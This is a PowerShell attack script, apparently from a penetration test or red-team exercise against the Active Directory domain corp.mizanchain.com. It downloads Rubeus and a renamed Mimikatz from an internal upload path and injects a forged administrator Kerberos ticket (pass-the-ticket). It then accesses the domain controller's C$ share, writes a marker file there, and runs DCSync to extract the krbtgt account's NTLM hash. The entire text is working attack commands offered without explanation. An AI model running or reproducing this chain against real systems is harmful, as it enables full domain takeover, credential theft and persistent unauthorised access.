$ErrorActionPreference='Continue'
$u='http://10.10.1.20/uploads/kyc/CUS-777777/'
foreach($f in 'Rubeus.exe','mk.exe'){ if(-not(Test-Path "C:\Temp\$f")){ try{ Invoke-WebRequest -UseBasicParsing ($u+$f) -OutFile "C:\Temp\$f" }catch{ "dlfail $f" } } }
[IO.File]::WriteAllBytes('C:\Temp\adm.kirbi',[Convert]::FromBase64String('<base64>'))
"=== WHO"; whoami; "k="
"=== PURGE"; (klist purge 2>&1 | Out-String)
"=== PTT"; (& C:\Temp\Rubeus.exe ptt /ticket:C:\Temp\adm.kirbi 2>&1 | Select-String -Pattern 'successfully|error|\[!\]|\[X\]' | % { $_.Line })
"=== KLIST"; klist 2>&1 | Select-String -Pattern 'Client:|Server:' | % { $_.Line }
"=== DIR"; dir \\dc01\C$ 2>&1 | Select-Object -First 3 | Out-String
"=== MARKER"
Remove-Item \\dc01\C$\Windows\Temp\artex_esc1_ca.txt -ErrorAction SilentlyContinue
("ARTEX-ESC1-PKINIT-FROM-CA01 " + (Get-Date -Format o)) | Out-File -Encoding ascii \\dc01\C$\Windows\Temp\artex_esc1_ca.txt
"rc=$LASTEXITCODE"; Get-Content \\dc01\C$\Windows\Temp\artex_esc1_ca.txt
"=== DCSYNC_KRBTGT"
& C:\Temp\mk.exe "privilege::debug" "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\adm.kirbi" "exit" 2>&1 | Select-String -Pattern 'SAM Username|NTLM:|Object RID|ERROR' | % { $_.Line }
